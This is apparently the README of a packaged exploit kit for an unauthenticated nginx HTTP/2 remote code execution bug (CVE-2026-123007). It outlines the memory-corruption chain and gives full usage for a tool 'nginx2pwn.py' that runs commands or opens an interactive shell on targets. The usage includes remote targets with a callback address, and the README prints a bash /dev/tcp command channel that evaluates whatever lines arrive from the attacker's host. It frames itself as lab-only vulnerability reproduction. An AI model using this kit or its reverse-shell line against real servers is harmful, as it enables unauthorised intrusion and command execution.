# nginx HTTP/2 远程代码执行复现工具包

> **用途**：在**自建的本地隔离靶场**中，复现 CVE-2026-123007（nginx HTTP/2 发送窗口记账缺陷 → 越界写 → 远程代码执行）。
> **禁止**：用于任何未获书面授权的真实目标。本文档所有命令默认只针对 `127.0.0.1` 上的容器靶标。

---

## 一句话原理

`ngx_http_v2_state_window_update()` 在计算可接受的 `WINDOW_UPDATE` 增量时，**只减去了 `h2c->send_window`，漏掉了已入队未发送的 `h2c->send_queued`**。攻击者先用大量 DATA 入队制造 `send_queued`，再通过 `RST_STREAM` 清理路径把额度回补给 `send_window`，即可把发送窗口推过 `2^31-1`；随后的 `send_window -= size` 发生整数下溢，导致 `ngx_memcpy` 以极大长度执行 —— 形成攻击者可达的**越界读写原语**。利用程序进一步用越界读泄露堆/镜像/libc 地址解除 ASLR，再用越界写覆盖 HTTP/2 连接的 `cleanup` 函数指针，最终以 `system()` 执行任意命令。

---

## 版本矩阵（复现成功的确定组合）

| 组件 | 取值 |
|---|---|
| 目标镜像 | `nginx@sha256:5ab5b0b01097420873a3f3330f44248e34a3c2a3e8d5ee30658aeae8cb7435da`（= nginx 1.31.8, Debian 13） |
| 漏洞版本 | nginx **1.31.8**（修复于 **1.31.9**，2026-11-18） |
| 利用实现 | `github.com/sfewer-r7/CVE-2026-123007` @ commit **ebff45f1** |
| 堆布局 profile | `golden-nginx-1.31.8-debian13-amd64` |
| 客户端运行时 | CPython **3.10+**（实测 3.13）；`cryptography==49.0.0`（见 `tools/requirements.txt`） |
| CPU 要求 | **必须**支持 `avx512f` + `avx512vl`（profile 依赖 glibc 的 EVEX 拷贝实现；实测 AMD Ryzen 9 9950X 通过） |
| 宿主实测 | Kali / 内核 6.19.14 / Docker 28.5.2 / OpenSSL 3.6.3 / gcc 15.2 |

---

## 完全离线（包内自带全部资源，构建后不再联网）

压包内已包含三项资源，脚本**优先使用本地副本**，无外网也可完成部署与利用：

| 资源 | 位置 | 说明 |
|---|---|---|
| Docker 镜像 | `vendor/images/nginx-rce-target-1.31.8.tar.gz` | 已带 tag `nginx-rce-target:1.31.8`，`docker load` 直接还原标签 |
| Python wheel | `vendor/wheels/` | `pip install --no-index --find-links` 离线安装 |
| 利用源码 | `vendor/exploit/CVE-2026-123007/` | 对应上游 commit `ebff45f1`（已剔除演示 GIF） |

**离线部署与利用（两步分离）**

```bash
# ① 部署：导入镜像 + 启动服务（含 worker 身份校验）
bash scripts/10-setup-target.sh

# ② 利用：单独验证（-u 指定目标）
python3 nginx2pwn.py -u https://127.0.0.1:19445/ --cmd "id" --cmd "hostname"
```

镜像完整性自校验（`10-setup-target.sh` 会打印）：载入后的 image ID 应为 `1ebe58b0003b24dba…`，与官方
`nginx@sha256:5ab5b0b0…` 一致（同一镜像内容，已实测比对）。

---

## 快速开始

### 方式 A：Python 一体化入口（推荐）

```bash
# 命令执行并回显（一次利用，可跑多条命令，不受 120B 限制）
./nginx2pwn.py -u https://127.0.0.1:19445/ --cmd "id" --cmd "uname -a" --cmd "ls /"

# 交互式 shell（自动 script 升级 PTY，本地终端直接接管）
./nginx2pwn.py -u https://127.0.0.1:19445/ --shell

# 远程目标：必须用 -L 指定目标可路由到的你自己的 IP
./nginx2pwn.py -u https://TARGET:443/ --cmd "id" -L 203.0.113.9 -P 9001
```

| 参数 | 作用 |
|---|---|
| `-u/--url` | 目标地址（`https://host:port/`，可省略 scheme） |
| `--cmd` | 执行命令并回显，**可重复**；内部只做一次利用，随后复用命令通道 |
| `--shell` | 交互式 shell（`tty`→`/dev/pts/N`） |
| `-L/--lhost` | 回连地址；本机 docker 靶标可省略（自动取 bridge 网关） |
| `-P/--lport` | 回连端口（默认 4567） |
| `--profile` | 堆布局 profile（默认 `golden-nginx-1.31.8-debian13-amd64`） |
| `--retries` | 建链/回连重试次数（默认 3） |
| `--rebuild` | **每次尝试前自动重建本地靶标**（`VERIFY=0`，保证堆纯净）。本地 lab 强烈建议加 |
| `-v` | 显示 exploit 完整输出 |

实现要点：`--cmd` 不是"每条命令打一次利用"，而是先用一次利用落地一个**命令通道**
（`bash -c 'exec 3<>/dev/tcp/H/P; while read -r l<&3; do eval "$l" >&3 2>&1; done'`，92B，在 120B 限制内），
之后逐条下发命令并按 marker 同步回显 —— 因此支持长命令、多条命令且只消耗一次利用。

### 方式 B：分步脚本（便于理解与排障）

```bash
# 0) 环境自检（docker/cc/python/avx512/镜像）
bash scripts/00-prereqs.sh

# 1) 拉取并固定利用实现（只在首次执行）
bash scripts/05-fetch-exploit.sh

# 2) 部署靶标并验证（VERIFY=1 会向 worker 发请求；利用前需 VERIFY=0 重建）
bash scripts/10-setup-target.sh

# 3A) 直接验证命令执行（落 marker，核对属主）
bash scripts/20-exploit.sh 'touch /tmp/pwn-proof'

# 3B) 或：拿到 TTY shell（自动重试 + PTY 升级）
bash scripts/30-get-shell.sh "id;tty;hostname"

# 4) 清理
bash scripts/99-cleanup.sh
```

**判定标准（唯一可信）**：`touch` 产生的文件在目标内**存在且属主 = nginx worker 运行用户**（默认 `101:101`）。
日志出现 "payload dispatched" 只代表**发送成功**，不代表执行成功。

---

## 目录结构

```
nginx-h2-rce-kit/
├── nginx2pwn.py                   ★ 一体化入口：-u 目标 / --cmd 回显 / --shell 交互
├── README.md                      总览与快速开始
├── VERSIONS.md                     版本固定清单
├── docs/
│   ├── 01-vulnerability-principle.md      漏洞原理（源码级）
│   ├── 02-reproduction-steps.md           完整复现步骤（含判定点）
│   ├── 03-troubleshooting.md              失败模式与排查（实测踩坑）
│   └── 04-supply-chain-audit.md           第三方利用仓库后门审计结论
├── scripts/
│   ├── 00-prereqs.sh               环境自检
│   ├── 05-fetch-exploit.sh         拉取并锁定利用实现 commit
│   ├── 10-setup-target.sh          部署靶标并验证可访问
│   ├── 20-exploit.sh               单次命令执行（marker 验证）
│   ├── 30-get-shell.sh             拿 TTY shell（自动重试）
│   └── 99-cleanup.sh               清理容器与进程
├── tools/
│   ├── nginx_shell.py              反向 shell 接收端（PTY 升级/批量/交互）
│   └── requirements.txt            Python 依赖（含版本锁）
├── conf/nginx.conf                 靶标配置（http2 + TLS + try_files）
├── evidence/                       实测会话与证据记录
└── third_party/CVE-2026-123007/    利用实现（由 05 脚本拉取，不随包分发）
```

---

## 影响与边界

| 项 | 说明 |
|---|---|
| 前置条件 | 目标启用 `http2`；攻击者网络可达；无需凭据 |
| 执行身份 | 目标 **nginx worker 的用户**。官方镜像默认 `nginx(101)`；若目标配置 `user root;` 则为 `root(0)` |
| 本次验证到的层级 | **未认证远程代码执行**（`uid=101` 与 `uid=0` 两种形态均实测） |
| 未验证 | 宿主 root / 容器逃逸（需内核 SCTP LPE，公开无武器化实现） |
| 成功率 | 单次约 105–115 秒；实测约 3/4 首次成功，失败表现为 `auxiliary pin N failed`（堆布局概率性）→ **必须重试** |
| 流量特征 | 单连接上行约 100–120 GiB（15 GiB 载体 + 85.9 亿帧 WINDOW_UPDATE），易被流量设备发现 |

---

## 参考

- 原理与链条：`https://xint.io/blog/nginx2root-remote-code-execution`
- 官方修复说明：`https://nginx.org/en/CHANGES`（1.31.9 条目，2026-11-18）
- 利用实现：`https://github.com/sfewer-r7/CVE-2026-123007`（已做后门审计，见 `docs/04`）
